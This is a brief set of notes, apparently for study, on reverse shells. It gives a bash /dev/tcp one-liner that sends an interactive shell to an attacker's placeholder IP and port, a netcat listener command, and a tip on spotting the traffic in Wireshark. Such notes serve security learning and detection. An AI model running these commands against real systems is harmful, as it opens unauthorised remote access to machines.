A reverse shell connects from the target to the attacker.  

The easiest way to create one is using netcat.
This is the command-
`/bin/bash -i >& /dev/tcp/{ip}/{port} 0>&1`

This is command for the listener-
`nc -nlv -p {port}`

# To catch a reverseshell-
Go to wireshark and select follow tcp stream.
